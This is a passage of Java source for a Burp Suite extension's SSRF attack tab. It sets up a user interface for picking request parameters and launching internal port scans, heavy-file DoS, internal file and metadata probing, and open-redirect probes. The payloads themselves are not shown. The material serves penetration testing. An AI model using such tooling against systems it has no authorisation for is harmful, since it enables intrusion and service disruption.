package ninja.ssrf;

import burp.IBurpExtenderCallbacks;
import burp.IExtensionHelpers;
import burp.IHttpRequestResponse;
import burp.IHttpService;
import burp.ITab;
import burp.IParameter;
import burp.IRequestInfo;

import ninja.ssrf.redirect.OpenRedirectDetector;
import ninja.ssrf.redirect.OpenRedirectPayloads;
import ninja.ssrf.ui.SortKeys;
import ninja.ssrf.ui.SortableTableHelper;

import javax.swing.*;
import javax.swing.SortOrder;
import javax.swing.table.AbstractTableModel;
import javax.swing.table.DefaultTableCellRenderer;
import javax.swing.text.DefaultHighlighter;
import javax.swing.text.Highlighter;
import javax.swing.text.BadLocationException;
import java.awt.*;
import java.awt.event.WindowAdapter;
import java.awt.event.WindowEvent;
import java.util.ArrayList;
import java.util.Collections;
import java.util.HashMap;
import java.util.LinkedHashSet;
import java.util.List;
import java.util.Map;
import java.util.regex.Matcher;
import java.util.regex.Pattern;
import java.util.Arrays;
import java.util.concurrent.ExecutorService;
import java.util.concurrent.Executors;
import java.util.concurrent.TimeUnit;
import java.util.concurrent.atomic.AtomicInteger;
import java.io.BufferedReader;
import java.io.File;
import java.nio.charset.StandardCharsets;
import java.nio.file.Files;

/**
 * Internal attack workspace used from NinjaSSRFTab.
 * Lets the user choose which parameters to attack per target URL.
 */
public class NinjaSSRFAttackTab extends JPanel implements ITab {

    private final IBurpExtenderCallbacks callbacks;
    private final IExtensionHelpers helpers;

    private final JComboBox<String> targetCombo;
    private final JTextArea requestArea;

    private final JComboBox<ParamGroup> groupCombo;
    private final DefaultListModel<String> availableModel = new DefaultListModel<>();
    private final JList<String> availableList = new JList<>(availableModel);
    /** Descriptor scan order before optional A–Z sort (for stable “scan order” mode). */
    private final java.util.List<String> availableListScanOrder = new java.util.ArrayList<>();
    private JComboBox<String> availableSortCombo;

    private final AttackParamsTableModel attackParamsModel = new AttackParamsTableModel();
    private final JTable attackParamsTable = new JTable(attackParamsModel);

    private final List<SSRFCandidate> targets = new ArrayList<>();
    private final Map<String, List<AttackParam>> paramsByKey = new HashMap<>();
    private List<ParamDescriptor> currentParamDescriptors = new ArrayList<>();

    private final Highlighter.HighlightPainter selectionHighlight =
            new DefaultHighlighter.DefaultHighlightPainter(new Color(255, 255, 150)); // yellow

    private int[] targetIndices; // 1-based numbering per target

    // Internal Port enumeration / XSPA configuration dialog components
    private JDialog configDialog;
    private JLabel configTargetLabel;
    private JRadioButton rbInternalEnum;
    private JRadioButton rbXspa;
    private JRadioButton rbInternal127;
    private JRadioButton rbInternalLocalhost;
    private JTextField xspaHostField;
    private JRadioButton rbHttp;
    private JRadioButton rbHttps;
    private JRadioButton rbDetStatus;
    private JRadioButton rbDetBody;
    private JRadioButton rbDetTime;
    private JRadioButton rbDetLength;
    private JTextArea attackLogArea;
    private JTable resultTable;
    private PortResultTableModel portResultModel;
    private JDialog attackDialog;
    private JLabel attackTargetLabel;
    private JTable attackTable;
    private AttackTableModel attackTableModel;
    private JTextArea attackRequestArea;
    private JTextArea attackResponseArea;
    // DoS via heavy file configuration / attack components
    private JDialog dosConfigDialog;
    private JLabel dosTargetLabel;
    private JComboBox<String> dosFileCombo;
    private JSpinner dosThreadsSpinner;
    private JSpinner dosMaxRequestsSpinner;
    private JDialog dosAttackDialog;
    private JTable dosAttackTable;
    private DosAttackTableModel dosAttackTableModel;
    private JTextArea dosAttackRequestArea;
    private JTextArea dosAttackResponseArea;
    private IHttpService dosAttackService;
    private volatile boolean dosStopRequested = false;
    private ExecutorService dosExecutor;

    // Internal file / metadata configuration / attack components
    private JDialog fileConfigDialog;
    private JLabel fileTargetLabel;
    private DefaultListModel<String> fileTargetsModel;
    private JList<String> fileTargetsList;
    private final java.util.List<String> fileTargetsScanOrder = new java.util.ArrayList<>();
    private JComboBox<String> fileTargetsSortCombo;
    private JCheckBox fileTryAllCheck;
    private JTextField fileCustomTargetField;
    private static final int FILE_METADATA_ATTACK_THREADS = 10;
    private static final int FILE_METADATA_ATTACK_MAX_REQUESTS = 200;
    private JDialog fileAttackDialog;
    private JTable fileAttackTable;
    private FileAttackTableModel fileAttackTableModel;
    private JTextArea fileAttackRequestArea;
    private JTextArea fileAttackResponseArea;
    private volatile boolean fileStopRequested = false;
    private ExecutorService fileExecutor;
    // Open redirect configuration / attack
    private JDialog openRedirectConfigDialog;
    private JLabel openRedirectTargetLabel;
    private JRadioButton openRedirectDefaultDomainRadio;
    private JRadioButton openRedirectCustomDomainRadio;
    private JTextField openRedirectCustomUrlField;
    private JCheckBox openRedirectExtraVariantsCheck;
    private JComboBox<String> openRedirectBypassCombo;
    private JSpinner openRedirectThreadsSpinner;
    private JSpinner openRedirectMaxRequestsSpinner;
    private JDialog openRedirectAttackDialog;
    private JLabel openRedirectAttackHeaderLabel;
    private RedirAttackTableModel openRedirectTableModel;
    private JTable openRedirectTable;
    private JTextArea openRedirectRequestArea;
    private JTextArea openRedirectResponseArea;
    private volatile boolean openRedirectStopRequested;
    private ExecutorService openRedirectExecutor;
    /** DoS stop: allow in-flight requests to finish before forced interruption. */
    private static final long DOS_GRACEFUL_STOP_WAIT_MS = 2500L;
    // Which attack type is currently active in the Attacks tab toolbar
    private AttackMode activeAttackMode = AttackMode.ALL;
    private enum AttackMode {
        ALL, INTERNAL_PORTS, DOS_HEAVY, FILE_METADATA, OPEN_REDIRECT, AUTO_EXPLOIT
    }
    /**
     * When true (e.g. opened from Extensions → Ninja SSRF), hide attack config buttons until
     * at least one row exists in "Parameters to attack", then show only buttons for {@link #activeAttackMode}.
     */
    private boolean hideAttackToolbarUntilParamsAdded = false;
    // Toolbar config buttons (bottom of Attacks tab)
    private JButton internalConfigButton;
    private JButton dosConfigButton;
    private JButton fileConfigButton;
    private JButton openRedirectConfigButton;
    private JButton autoExploitButton;
    /** Holds internal / DoS / file / open-redirect config buttons; whole panel hidden until params when deferred. */
    private JPanel attackConfigBar;
    private JTextField portStartField;
    private JTextField portEndField;
    private JComboBox<String> ninjaBypassesCombo;

    // Threaded scanning control
    private volatile boolean scanRunning = false;
    private volatile boolean stopRequested = false;
    private ExecutorService scanExecutor;

    /**
     * Above this many ports, skip per-probe attack log lines, attack table rows, and per-sort
     * during the scan (major Burp UI lag otherwise). Open/suspicious ports are re-probed once
     * at the end to populate the attack table.
     */
    private static final int PORT_SCAN_HEAVY_THRESHOLD = 768;

    // Common ports to service names for nicer results display
    private static final Map<Integer, String> COMMON_PORT_SERVICES = new HashMap<>();
    static {
        COMMON_PORT_SERVICES.put(20, "FTP-data");
        COMMON_PORT_SERVICES.put(21, "FTP");
        COMMON_PORT_SERVICES.put(22, "SSH");
        COMMON_PORT_SERVICES.put(23, "Telnet");
        COMMON_PORT_SERVICES.put(25, "SMTP");
        COMMON_PORT_SERVICES.put(53, "DNS");
        COMMON_PORT_SERVICES.put(80, "HTTP");
        COMMON_PORT_SERVICES.put(110, "POP3");
        COMMON_PORT_SERVICES.put(143, "IMAP");
        COMMON_PORT_SERVICES.put(389, "LDAP");
        COMMON_PORT_SERVICES.put(443, "HTTPS");
        COMMON_PORT_SERVICES.put(465, "SMTPS");
        COMMON_PORT_SERVICES.put(587, "SMTP (submission)");
        COMMON_PORT_SERVICES.put(993, "IMAPS");
        COMMON_PORT_SERVICES.put(995, "POP3S");
        COMMON_PORT_SERVICES.put(1433, "MSSQL");
        COMMON_PORT_SERVICES.put(1521, "Oracle DB");
        COMMON_PORT_SERVICES.put(2375, "Docker API");
        COMMON_PORT_SERVICES.put(2376, "Docker API (TLS)");
        COMMON_PORT_SERVICES.put(3306, "MySQL");
        COMMON_PORT_SERVICES.put(3389, "RDP");
        COMMON_PORT_SERVICES.put(5432, "PostgreSQL");
        COMMON_PORT_SERVICES.put(5601, "Kibana");
        COMMON_PORT_SERVICES.put(5900, "VNC");
        COMMON_PORT_SERVICES.put(6379, "Redis");
        COMMON_PORT_SERVICES.put(7001, "WebLogic");
        COMMON_PORT_SERVICES.put(7002, "WebLogic HTTPS");
        COMMON_PORT_SERVICES.put(8000, "HTTP-alt");
        COMMON_PORT_SERVICES.put(8001, "HTTP-alt");
        COMMON_PORT_SERVICES.put(8080, "HTTP-alt");
        COMMON_PORT_SERVICES.put(8081, "HTTP-alt");
        COMMON_PORT_SERVICES.put(8443, "HTTPS-alt");
        COMMON_PORT_SERVICES.put(9080, "HTTP-alt");
    }

    /**
     * Burp / FlatLAF often shows {@link JLabel} HTML as raw tags; {@link JEditorPane} renders reliably.
     */
    private static JComponent burpFriendlyHtmlHint(int widthPx, String innerHtml) {
        String doc = "<html><head></head><body style='margin:0;padding:0;width:" + widthPx
                + "px;font-family:Dialog;font-size:12px;'>" + innerHtml + "</body></html>";
        JEditorPane pane = new JEditorPane("text/html", doc);
        pane.setEditable(false);
        pane.setOpaque(false);
        pane.setFocusable(false);
        pane.putClientProperty(JEditorPane.HONOR_DISPLAY_PROPERTIES, Boolean.TRUE);
        pane.setBorder(BorderFactory.createEmptyBorder(0, 0, 6, 0));
        return pane;
    }

    /** Parse {@code HTTP/1.x 123} from raw bytes when {@code analyzeResponse} fails or returns no code. */
    private static int parseHttpStatusLine(byte[] responseBytes, IExtensionHelpers helpers) {
        if (responseBytes == null || responseBytes.length == 0) {
            return -1;
        }
        int n = Math.min(responseBytes.length, 512);
        String head = helpers.bytesToString(java.util.Arrays.copyOf(responseBytes, n));
        Matcher m = Pattern.compile("(?m)^HTTP/[\\d.]+\\s+(\\d{3})\\b").matcher(head);
        if (m.find()) {
            try {
                return Integer.parseInt(m.group(1));
            } catch (NumberFormatException ignored) {
                return -1;
            }
        }
        return -1;
    }

    public NinjaSSRFAttackTab(IBurpExtenderCallbacks callbacks) {
        this.callbacks = callbacks;
        this.helpers = callbacks.getHelpers();

        setLayout(new BorderLayout());

        // Top: target selector with numbering + Close button
        JPanel top = new JPanel(new BorderLayout(5, 5));
        JLabel lbl = new JLabel("Target:");
        targetCombo = new JComboBox<>();
        targetCombo.addActionListener(e -> onTargetChanged());
        top.add(lbl, BorderLayout.WEST);
        top.add(targetCombo, BorderLayout.CENTER);
        JButton downloadAttackLogBtn = new JButton("Download attack log...");
        downloadAttackLogBtn.addActionListener(e -> downloadAttackDebugLog());
        JButton closeTabBtn = new JButton("Close");
        closeTabBtn.addActionListener(e -> {
            java.awt.Component parent = SwingUtilities.getAncestorOfClass(NinjaSSRFTab.class, this);
            if (parent instanceof NinjaSSRFTab) {
                ((NinjaSSRFTab) parent).closeAttackTab();
            }
        });
        JPanel topRight = new JPanel(new FlowLayout(FlowLayout.RIGHT, 4, 0));
        topRight.add(downloadAttackLogBtn);
        topRight.add(closeTabBtn);
        top.add(topRight, BorderLayout.EAST);
        add(top, BorderLayout.NORTH);

        // Request viewer
        requestArea = new JTextArea(10, 100);
        requestArea.setEditable(false);
        requestArea.setFont(new Font("Monospaced", Font.PLAIN, 13));
        requestArea.setForeground(Color.BLACK);
        requestArea.setBackground(new Color(250, 250, 245));
        requestArea.setLineWrap(true);
        requestArea.setWrapStyleWord(true);
        JScrollPane reqScroll = new JScrollPane(requestArea);
        reqScroll.setBorder(BorderFactory.createTitledBorder("Request"));

        // Parameter panels
        JPanel paramsPanel = new JPanel(new GridLayout(1, 2, 8, 0));

        // Left: Available parameters, grouped
        JPanel leftParams = new JPanel(new BorderLayout(4, 4));
        groupCombo = new JComboBox<>(ParamGroup.values());
        groupCombo.addActionListener(e -> refreshAvailableList());
        leftParams.add(groupCombo, BorderLayout.NORTH);

        availableList.setSelectionMode(ListSelectionModel.SINGLE_SELECTION);
        availableList.addListSelectionListener(e -> {
            if (!e.getValueIsAdjusting()) onAvailableSelected();
        });
        availableList.setCellRenderer(new AvailableParamRenderer());
        availableList.addMouseListener(new java.awt.event.MouseAdapter() {
            @Override
            public void mouseClicked(java.awt.event.MouseEvent e) {
                int index = availableList.locationToIndex(e.getPoint());
                if (index < 0) return;
                availableList.setSelectedIndex(index);

                // Treat clicks near the right edge of the cell as a click on the [+] "button".
                java.awt.Rectangle cellBounds = availableList.getCellBounds(index, index);
                if (cellBounds != null) {
                    int hotspotWidth = 40; // rightmost pixels reserved for [+]
                    int hotspotStartX = cellBounds.x + cellBounds.width - hotspotWidth;
                    if (e.getX() >= hotspotStartX) {
                        addSelectedParams();
                    }
                }
            }
        });
        JPanel availableWrap = new JPanel(new BorderLayout(0, 4));
        availableSortCombo = new JComboBox<>(new String[] {
                "Order: scan order", "A–Z", "Z–A"
        });
        availableSortCombo.setToolTipText("Sort the available-parameter list; selection matches by label.");
        availableSortCombo.addActionListener(e -> resortAvailableListModel());
        availableWrap.add(availableSortCombo, BorderLayout.NORTH);
        availableWrap.add(new JScrollPane(availableList), BorderLayout.CENTER);
        leftParams.add(availableWrap, BorderLayout.CENTER);
        leftParams.setBorder(BorderFactory.createTitledBorder("Available parameters"));

        // Right: parameters to attack, with small Remove button on the right
        JPanel rightParams = new JPanel(new BorderLayout(4, 4));
        attackParamsTable.setFillsViewportHeight(true);
        SortableTableHelper.install(attackParamsTable, 0, SortOrder.DESCENDING);
        attackParamsTable.getColumnModel().getColumn(0).setCellRenderer(SortableTableHelper.newViewRowNumberRenderer());
        rightParams.setBorder(BorderFactory.createTitledBorder("Parameters to attack"));
        rightParams.add(new JScrollPane(attackParamsTable), BorderLayout.CENTER);

        JButton removeParamBtn = new JButton("X");
        removeParamBtn.setFont(removeParamBtn.getFont().deriveFont(11f));
        removeParamBtn.setMargin(new Insets(0, 10, 0, 10));
        removeParamBtn.setPreferredSize(new Dimension(36, 18));
        removeParamBtn.addActionListener(e -> removeSelectedAttackParam());
        JPanel rightButtonsEast = new JPanel(new GridLayout(2, 1, 0, 4));
        rightButtonsEast.add(removeParamBtn);
        rightParams.add(rightButtonsEast, BorderLayout.EAST);

        paramsPanel.add(leftParams);
        paramsPanel.add(rightParams);

        JSplitPane split = new JSplitPane(JSplitPane.VERTICAL_SPLIT, reqScroll, paramsPanel);
        split.setResizeWeight(0.5);
        add(split, BorderLayout.CENTER);

        internalConfigButton = new JButton("Internal Port enumeration / XSPA configuration");
        internalConfigButton.addActionListener(e -> {
            java.awt.Component parent = SwingUtilities.getAncestorOfClass(NinjaSSRFTab.class, this);
            if (parent instanceof NinjaSSRFTab) {
                ((NinjaSSRFTab) parent).openInternalConfigForCurrentTarget();
            }
        });
        dosConfigButton = new JButton("Heavy file DoS configuration");
        dosConfigButton.addActionListener(e -> {
            java.awt.Component parent = SwingUtilities.getAncestorOfClass(NinjaSSRFTab.class, this);
            if (parent instanceof NinjaSSRFTab) {
                ((NinjaSSRFTab) parent).openDosConfigForCurrentTarget();
            }
        });
        fileConfigButton = new JButton("Internal file / metadata configuration");
        fileConfigButton.addActionListener(e -> {
            java.awt.Component parent = SwingUtilities.getAncestorOfClass(NinjaSSRFTab.class, this);
            if (parent instanceof NinjaSSRFTab) {
                ((NinjaSSRFTab) parent).openFileConfigForCurrentTarget();
            }
        });
        attackConfigBar = new JPanel(new FlowLayout(FlowLayout.CENTER, 10, 0));
        attackConfigBar.add(internalConfigButton);
        attackConfigBar.add(dosConfigButton);
        attackConfigBar.add(fileConfigButton);
        openRedirectConfigButton = new JButton("Open redirect configuration…");
        openRedirectConfigButton.setToolTipText(
                "After choosing parameters above, open scan settings and start the open-redirect probe.");
        openRedirectConfigButton.addActionListener(e -> {
            java.awt.Component parent = SwingUtilities.getAncestorOfClass(NinjaSSRFTab.class, this);
            if (parent instanceof NinjaSSRFTab) {
                ((NinjaSSRFTab) parent).openOpenRedirectConfigForCurrentTarget();
            }
        });
        attackConfigBar.add(openRedirectConfigButton);
        autoExploitButton = new JButton("Run Detection Module");
        autoExploitButton.setToolTipText("Use current target + selected Parameters to attack in SSRF Detection.");
        autoExploitButton.addActionListener(e -> {
            java.awt.Component parent = SwingUtilities.getAncestorOfClass(NinjaSSRFTab.class, this);
            if (parent instanceof NinjaSSRFTab) {
                ((NinjaSSRFTab) parent).openAutoExploitForCurrentTargetFromParamSelector();
            }
        });
        attackConfigBar.add(autoExploitButton);
        updateAttackToolbarVisibility();
        add(attackConfigBar, BorderLayout.SOUTH);
    }

    /**
     * When {@code true}, attack configuration buttons stay hidden until the user adds at least one
     * parameter under "Parameters to attack". Analysis-driven opens leave this {@code false}.
     */
    public void setHideAttackToolbarUntilParamsAdded(boolean hide) {
        this.hideAttackToolbarUntilParamsAdded = hide;
        updateAttackToolbarVisibility();
    }

    public void setActiveAttackModeInternalPorts() {
        this.activeAttackMode = AttackMode.INTERNAL_PORTS;
        updateAttackToolbarVisibility();
    }

    public void setActiveAttackModeDosHeavy() {
        this.activeAttackMode = AttackMode.DOS_HEAVY;
        updateAttackToolbarVisibility();
    }

    public void setActiveAttackModeFileMetadata() {
        this.activeAttackMode = AttackMode.FILE_METADATA;
        updateAttackToolbarVisibility();
    }

    public void setActiveAttackModeOpenRedirect() {
        this.activeAttackMode = AttackMode.OPEN_REDIRECT;
        updateAttackToolbarVisibility();
    }

    public void setActiveAttackModeAll() {
        this.activeAttackMode = AttackMode.ALL;
        updateAttackToolbarVisibility();
    }

    public void setActiveAttackModeAutoExploit() {
        this.activeAttackMode = AttackMode.AUTO_EXPLOIT;
        updateAttackToolbarVisibility();
    }

    private void updateAttackToolbarVisibility() {
        if (internalConfigButton == null || dosConfigButton == null || fileConfigButton == null
                || openRedirectConfigButton == null || autoExploitButton == null || attackConfigBar == null) {
            return;
        }
        if (hideAttackToolbarUntilParamsAdded && attackParamsModel.getRowCount() == 0) {
            attackConfigBar.setVisible(false);
            return;
        }
        attackConfigBar.setVisible(true);
        switch (activeAttackMode) {
            case INTERNAL_PORTS:
                internalConfigButton.setVisible(true);
                dosConfigButton.setVisible(false);
                fileConfigButton.setVisible(false);
                openRedirectConfigButton.setVisible(false);
                autoExploitButton.setVisible(false);
                break;
            case DOS_HEAVY:
                internalConfigButton.setVisible(false);
                dosConfigButton.setVisible(true);
                fileConfigButton.setVisible(false);
                openRedirectConfigButton.setVisible(false);
                autoExploitButton.setVisible(false);
                break;
            case FILE_METADATA:
                internalConfigButton.setVisible(false);
                dosConfigButton.setVisible(false);
                fileConfigButton.setVisible(true);
                openRedirectConfigButton.setVisible(false);
                autoExploitButton.setVisible(false);
                break;
            case OPEN_REDIRECT:
                internalConfigButton.setVisible(false);
                dosConfigButton.setVisible(false);
                fileConfigButton.setVisible(false);
                openRedirectConfigButton.setVisible(true);
                autoExploitButton.setVisible(false);
                break;
            case AUTO_EXPLOIT:
                internalConfigButton.setVisible(false);
                dosConfigButton.setVisible(false);
                fileConfigButton.setVisible(false);
                openRedirectConfigButton.setVisible(false);
                autoExploitButton.setVisible(true);
                break;
            case ALL:
            default:
                internalConfigButton.setVisible(true);
                dosConfigButton.setVisible(true);
                fileConfigButton.setVisible(true);
                openRedirectConfigButton.setVisible(true);
                autoExploitButton.setVisible(true);
                break;
        }
    }

    /** Current target request selected in this Param selector tab. */
    public IHttpRequestResponse getCurrentTargetMessageForAutoExploit() {
        int idx = targetCombo.getSelectedIndex();
        if (idx < 0 || idx >= targets.size()) {
            return null;
        }
        return targets.get(idx).getMessageInfo();
    }

    /**
     * Selected "Parameters to attack" rows for the current target as key strings: {@code name + "\0" + location}.
     */
    public List<String> getCurrentTargetAttackParamKeysForAutoExploit() {
        int idx = targetCombo.getSelectedIndex();
        if (idx < 0) {
            return new ArrayList<>();
        }
        int targetNum = idx + 1;
        List<String> keys = new ArrayList<>();
        for (AttackParam ap : attackParamsModel.rows) {
            if (ap.targetIndex == targetNum && ap.name != null && ap.location != null) {
                keys.add(ap.name + "\0" + ap.location);
            }
        }
        return keys;
    }

    /**
     * Called by the analysis tab when the user selects "Attack All".
     * De-duplicates by method+URL and numbers targets starting from 1.
     */
    public void openAttackFor(List<SSRFCandidate> selected) {
        if (selected == null || selected.isEmpty()) {
            return;
        }
        Map<String, SSRFCandidate> byKey = new HashMap<>();
        for (SSRFCandidate c : selected) {
            byKey.putIfAbsent(keyFor(c), c);
        }
        targets.clear();
        targets.addAll(byKey.values());

        targetIndices = new int[targets.size()];
        targetCombo.removeAllItems();
        for (int i = 0; i < targets.size(); i++) {
            SSRFCandidate c = targets.get(i);
            int num = i + 1;
            targetIndices[i] = num;
            String label = "#" + num + " [" + c.getMethod() + "] " + c.getUrl();
            targetCombo.addItem(label);
        }
        if (!targets.isEmpty()) {
            targetCombo.setSelectedIndex(0);
            loadTarget(0, true);
        }
    }

    /**
     * Prepare the DoS via heavy file configuration for the currently selected target.
     * Called when the user opens the DoS/Heavy-file configuration tab.
     */
    public void showDosConfigForCurrentTarget() {
        int idx = targetCombo.getSelectedIndex();
        if (idx < 0 || idx >= targets.size()) {
            return;
        }
        SSRFCandidate c = targets.get(idx);
        ensureDosConfigDialog();
        String label = "#" + targetIndices[idx] + " [" + c.getMethod() + "] " + c.getUrl();
        dosTargetLabel.setText(label);
    }

    /**
     * Prepare the Internal file / metadata configuration for the currently selected target.
     * Called when the user opens the Internal files / Metadata configuration tab.
     */
    public void showFileConfigForCurrentTarget() {
        int idx = targetCombo.getSelectedIndex();
        if (idx < 0 || idx >= targets.size()) {
            return;
        }
        SSRFCandidate c = targets.get(idx);
        ensureFileConfigDialog();
        String label = "#" + targetIndices[idx] + " [" + c.getMethod() + "] " + c.getUrl();
        fileTargetLabel.setText(label);
    }

    private void onTargetChanged() {
        int idx = targetCombo.getSelectedIndex();
        if (idx >= 0 && idx < targets.size()) {
            loadTarget(idx, false);
        }
    }

    private void loadTarget(int idx, boolean firstTimeForSelection) {
        SSRFCandidate c = targets.get(idx);
        IHttpRequestResponse msg = c.getMessageInfo();
        if (msg == null) {
            requestArea.setText("");
            availableModel.clear();
            currentParamDescriptors = new ArrayList<>();
            attackParamsModel.setParams(new ArrayList<>());
            SortableTableHelper.refreshSort(attackParamsTable);
            updateAttackToolbarVisibility();
            return;
        }
        byte[] req = msg.getRequest();
        if (req == null) {
            requestArea.setText("");
            availableModel.clear();
            currentParamDescriptors = new ArrayList<>();
            attackParamsModel.setParams(new ArrayList<>());
            SortableTableHelper.refreshSort(attackParamsTable);
            updateAttackToolbarVisibility();
            return;
        }
        String reqText = helpers.bytesToString(req);
        requestArea.setText(reqText);
        clearHighlights();

        IRequestInfo info = helpers.analyzeRequest(msg.getHttpService(), req);
        java.util.List<IParameter> params = info.getParameters();
        java.util.List<ParamDescriptor> descriptors = new ArrayList<>();

        int bodyOffset = info.getBodyOffset();

        // URL, body, cookie params (JSON/XML/multipart slots are body-like in Burp but not PARAM_BODY)
        if (params != null) {
            for (IParameter p : params) {
                String name = p.getName();
                byte type = p.getType();
                ParamGroup group;
                if (type == IParameter.PARAM_URL) {
                    group = ParamGroup.URL_PARAMS;
                } else if (type == IParameter.PARAM_COOKIE) {
                    group = ParamGroup.COOKIES;
                } else if (isBodyLikeBurpParameter(type)) {
                    group = ParamGroup.BODY_PARAMS;
                } else {
                    group = ParamGroup.OTHER;
                }
                descriptors.add(new ParamDescriptor(name, type, group, p.getValueStart(), p.getValueEnd()));
            }
        }

        // Headers group
        java.util.List<String> headers = info.getHeaders();
        if (headers != null && headers.size() > 1) { // skip request line
            StringBuilder sb = new StringBuilder(reqText);
            int headerStartOffset = reqText.indexOf("\r\n") + 2; // after request line
            for (int i = 1; i < headers.size(); i++) {
                String h = headers.get(i);
                int idxInText = reqText.indexOf(h, headerStartOffset);
                if (idxInText >= 0) {
                    int end = idxInText + h.length();
                    descriptors.add(new ParamDescriptor(h, (byte)0, ParamGroup.HEADERS, idxInText, end));
                    headerStartOffset = end;
                }
            }
        }

        currentParamDescriptors = descriptors;
        refreshAvailableList();

        String key = keyFor(c);
        List<AttackParam> current = paramsByKey.get(key);
        if (current == null) {
            current = new ArrayList<>();
            // Pre-seed with the auto-detected parameter (if any).
            String autoName = c.getParamName();
            if (autoName != null && !autoName.isEmpty() && params != null) {
                for (IParameter p : params) {
                    if (autoName.equals(p.getName())) {
                        String loc = typeLabel(p.getType());
                        current.add(new AttackParam(targetIndices[idx], autoName, loc, "auto", SortKeys.next()));
                        break;
                    }
                }
            }
            paramsByKey.put(key, current);
        }
        attackParamsModel.setParams(current);
        SortableTableHelper.refreshSort(attackParamsTable);
        updateAttackToolbarVisibility();
    }

    private void refreshAvailableList() {
        availableListScanOrder.clear();
        availableModel.clear();
        if (currentParamDescriptors == null) return;
        ParamGroup selectedGroup = (ParamGroup) groupCombo.getSelectedItem();
        if (selectedGroup == null) selectedGroup = ParamGroup.URL_PARAMS;
        for (ParamDescriptor d : currentParamDescriptors) {
            if (groupOf(d) != selectedGroup) continue;
            String label = d.name;
            if (selectedGroup == ParamGroup.HEADERS) {
                label = d.name; // full header line
            }
            availableListScanOrder.add(label);
        }
        applyAvailableListSort();
    }

    private void applyAvailableListSort() {
        if (availableSortCombo == null) {
            return;
        }
        java.util.List<String> items = new java.util.ArrayList<>(availableListScanOrder);
        int mode = availableSortCombo.getSelectedIndex();
        if (mode == 1) {
            items.sort(String.CASE_INSENSITIVE_ORDER);
        } else if (mode == 2) {
            items.sort((a, b) -> b.compareToIgnoreCase(a));
        }
        availableModel.clear();
        for (String s : items) {
            availableModel.addElement(s);
        }
    }

    private void resortAvailableListModel() {
        applyAvailableListSort();
    }

    private void applyFileTargetsSort() {
        if (fileTargetsModel == null || fileTargetsSortCombo == null) {
            return;
        }
        java.util.List<String> items = new java.util.ArrayList<>(fileTargetsScanOrder);
        int mode = fileTargetsSortCombo.getSelectedIndex();
        if (mode == 1) {
            items.sort(String.CASE_INSENSITIVE_ORDER);
        } else if (mode == 2) {
            items.sort((a, b) -> b.compareToIgnoreCase(a));
        }
        fileTargetsModel.clear();
        for (String s : items) {
            fileTargetsModel.addElement(s);
        }
    }

    private ParamDescriptor findDescriptorForAvailableSelection() {
        String selectedLabel = availableList.getSelectedValue();
        if (selectedLabel == null || currentParamDescriptors == null) {
            return null;
        }
        ParamGroup selectedGroup = (ParamGroup) groupCombo.getSelectedItem();
        if (selectedGroup == null) {
            selectedGroup = ParamGroup.URL_PARAMS;
        }
        for (ParamDescriptor d : currentParamDescriptors) {
            if (groupOf(d) != selectedGroup) {
                continue;
            }
            String label = d.name;
            if (selectedLabel.equals(label)) {
                return d;
            }
        }
        return null;
    }

    private void onAvailableSelected() {
        clearHighlights();
        ParamDescriptor d = findDescriptorForAvailableSelection();
        if (d == null) {
            return;
        }
        if (d.start >= 0 && d.end > d.start) {
            Highlighter h = requestArea.getHighlighter();
            try {
                h.addHighlight(d.start, d.end, selectionHighlight);
                requestArea.setCaretPosition(d.start);
            } catch (BadLocationException ignored) {}
        }
    }

    private void clearHighlights() {
        requestArea.getHighlighter().removeAllHighlights();
    }

    private void addSelectedParams() {
        int targetIdx = targetCombo.getSelectedIndex();
        if (targetIdx < 0 || targetIdx >= targets.size()) return;
        SSRFCandidate target = targets.get(targetIdx);
        String key = keyFor(target);
        List<AttackParam> list = paramsByKey.computeIfAbsent(key, k -> new ArrayList<>());

        if (availableList.getSelectedIndex() < 0) {
            return;
        }

        ParamGroup selectedGroup = (ParamGroup) groupCombo.getSelectedItem();
        if (selectedGroup == null) {
            selectedGroup = ParamGroup.URL_PARAMS;
        }

        ParamDescriptor d = findDescriptorForAvailableSelection();
        if (d == null) {
            return;
        }
        String loc = groupLabel(selectedGroup, d.type);
        boolean exists = list.stream().anyMatch(ap -> ap.targetIndex == targetIndices[targetIdx]
                && ap.name.equals(d.name) && ap.location.equals(loc));
        if (!exists) {
            list.add(new AttackParam(targetIndices[targetIdx], d.name, loc, "manual", SortKeys.next()));
        }
        attackParamsModel.setParams(list);
        SortableTableHelper.refreshSort(attackParamsTable);
        updateAttackToolbarVisibility();
    }

    private void removeSelectedAttackParam() {
        int viewRow = attackParamsTable.getSelectedRow();
        if (viewRow < 0) {
            return;
        }
        int modelRow = SortableTableHelper.viewToModel(attackParamsTable, viewRow);
        int targetIdx = targetCombo.getSelectedIndex();
        if (targetIdx < 0 || targetIdx >= targets.size()) {
            return;
        }
        SSRFCandidate target = targets.get(targetIdx);
        String key = keyFor(target);
        List<AttackParam> list = paramsByKey.get(key);
        if (list == null || modelRow < 0 || modelRow >= list.size()) {
            return;
        }
        list.remove(modelRow);
        attackParamsModel.setParams(list);
        SortableTableHelper.refreshSort(attackParamsTable);
        updateAttackToolbarVisibility();
    }

    private static boolean isBodyLikeBurpParameter(byte type) {
        return type == IParameter.PARAM_BODY
                || type == IParameter.PARAM_JSON
                || type == IParameter.PARAM_XML
                || type == IParameter.PARAM_XML_ATTR
                || type == IParameter.PARAM_MULTIPART_ATTR;
    }

    /** Location label from {@link #groupLabel} for body-tab params (including JSON/XML/multipart). */
    private static boolean isBodyLikeAttackParamLocation(String loc) {
        return "Body".equals(loc) || "JSON".equals(loc) || "XML".equals(loc) || "Multipart".equals(loc);
    }

    private static String typeLabel(byte type) {
        if (type == IParameter.PARAM_URL) return "URL";
        if (type == IParameter.PARAM_BODY) return "Body";
        if (type == IParameter.PARAM_COOKIE) return "Cookie";
        if (type == IParameter.PARAM_JSON) return "JSON";
        if (type == IParameter.PARAM_XML || type == IParameter.PARAM_XML_ATTR) return "XML";
        if (type == IParameter.PARAM_MULTIPART_ATTR) return "Multipart";
        return "Other";
    }

    private static String keyFor(SSRFCandidate c) {
        if (c.getDetectionType() == SSRFCandidate.DetectionType.MANUAL) {
            return "manual|" + c.getInsertionOrder();
        }
        return c.getMethod() + "|" + c.getUrl();
    }

    private static ParamGroup groupOf(ParamDescriptor d) {
        return d.group;
    }

    private static String groupLabel(ParamGroup g, byte type) {
        switch (g) {
            case URL_PARAMS:
                return "URL";
            case BODY_PARAMS:
                if (type == IParameter.PARAM_JSON) return "JSON";
                if (type == IParameter.PARAM_XML || type == IParameter.PARAM_XML_ATTR) return "XML";
